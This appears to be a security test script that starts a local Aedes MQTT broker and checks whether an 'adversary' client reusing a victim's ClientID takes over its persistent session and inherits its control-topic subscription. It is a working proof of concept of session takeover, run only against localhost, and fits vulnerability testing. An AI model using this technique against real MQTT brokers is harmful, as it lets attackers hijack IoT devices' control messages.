#!/usr/bin/env node
// Representative dynamic test for F4: ClientID reuse and session takeover.
// Target: Aedes. The script starts a local Aedes broker so it is self-contained.

const net = require('net');
const mqtt = require('mqtt');
const { Aedes } = require('aedes');

const PORT = Number(process.env.PORT || 1884);
const CLIENT_ID = process.env.CLIENT_ID || 'iot-sensor-01';
const CONTROL_TOPIC = process.env.CONTROL_TOPIC || 'iot-sensor-01/control';

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

async function connect(port, options) {
  const client = mqtt.connect(`mqtt://localhost:${port}`, {
    reconnectPeriod: 0,
    ...options,
  });
  await new Promise((resolve, reject) => {
    client.once('connect', resolve);
    client.once('error', reject);
  });
  return client;
}

async function main() {
  console.log('F4 representative test: ClientID reuse and session takeover');
  console.log(`Local Aedes port: ${PORT}`);

  const broker = new Aedes({ id: 'f4-session-test' });
  const server = net.createServer(broker.handle);
  await new Promise((resolve) => server.listen(PORT, resolve));

  const victim = await connect(PORT, { clientId: CLIENT_ID, clean: false });
  let victimClosed = false;
  victim.once('close', () => { victimClosed = true; });
  await new Promise((resolve) => victim.subscribe(CONTROL_TOPIC, { qos: 1 }, resolve));
  await sleep(300);

  const adversary = await connect(PORT, { clientId: CLIENT_ID, clean: false });
  await sleep(500);
  let adversaryReceived = null;
  adversary.on('message', (topic, payload) => {
    if (topic === CONTROL_TOPIC) adversaryReceived = payload.toString();
  });

  const publisher = await connect(PORT, { clientId: `publisher-${Date.now()}`, clean: true });
  publisher.publish(CONTROL_TOPIC, 'SESSION_INHERITED', { qos: 1 });
  await sleep(800);

  console.log('Victim connection closed:', victimClosed);
  console.log('Adversary received inherited subscription:', adversaryReceived || '(none)');
  const confirmed = victimClosed && adversaryReceived === 'SESSION_INHERITED';
  console.log(confirmed ? 'CONFIRMED: session takeover and subscription inheritance.' : 'NOT_REPRODUCED.');
  process.exitCode = confirmed ? 0 : 1;

  publisher.end(true);
  adversary.end(true);
  victim.end(true);
  await new Promise((resolve) => server.close(resolve));
  broker.close();
}

main().catch((err) => {
  console.error(err.message);
  process.exitCode = 1;
});
